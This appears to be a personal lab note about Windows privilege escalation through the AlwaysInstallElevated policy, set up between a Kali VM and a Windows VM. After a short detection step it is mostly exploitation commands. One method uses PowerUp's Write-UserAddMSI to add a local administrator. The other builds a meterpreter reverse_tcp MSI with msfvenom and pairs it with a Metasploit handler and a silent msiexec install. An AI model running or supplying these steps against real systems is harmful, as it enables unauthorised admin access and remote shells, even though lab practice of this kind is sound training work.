### **Detection**  

Windows VM

1. Open command prompt and type: **reg query HKLM\Software\Policies\Microsoft\Windows\Installer  
2. From the output, notice that “AlwaysInstallElevated” value is 1.  
3. ![[Pasted image 20250504234058.png]]
4. 0x01 means its on
5. In command prompt type: **reg query HKCU\Software\Policies\Microsoft\Windows\Installer  
6. From the output, notice that “AlwaysInstallElevated” value is 1.
7. from [[Escalation via AutoRun]] go to powerup folder on windows machine
8. open a command window
9. powershell -ep bypass
10.  .\PowerUp.ps1
11. Invoke-AllChecks
12. Check for AlwaysInstallElevated
13. ![[Pasted image 20250504235311.png]]
14. use the same name used there it can be different
15. Write-UserAddMSI
16. net localgroup administrators
17. In powerup folder you can see useradd file, double click it it will run.
18. add username and password 
19. net localgroup administrators
20. now the username is been added to administrator as that package was install as elevated access.

### **Exploitation Method 2**

Kali VM

1. Open command prompt and type: msfconsole  
2. In Metasploit (msf > prompt) type: use multi/handler  
3. In Metasploit (msf > prompt) type: set payload windows/meterpreter/reverse_tcp  
4. In Metasploit (msf > prompt) type: set lhost kaliip  
5. In Metasploit (msf > prompt) type: run  
6. Open an additional command prompt and type: msfvenom -p windows/meterpreter/reverse_tcp lhost=kaliip -f msi -o setup.msi  
7. Copy the generated file, setup.msi, to the Windows VM.  

Windows VM

1.Place ‘setup.msi’ in ‘C:\Temp’.  
2.Open command prompt and type: **msiexec /quiet /qn /i** **C:\Temp\setup.msi**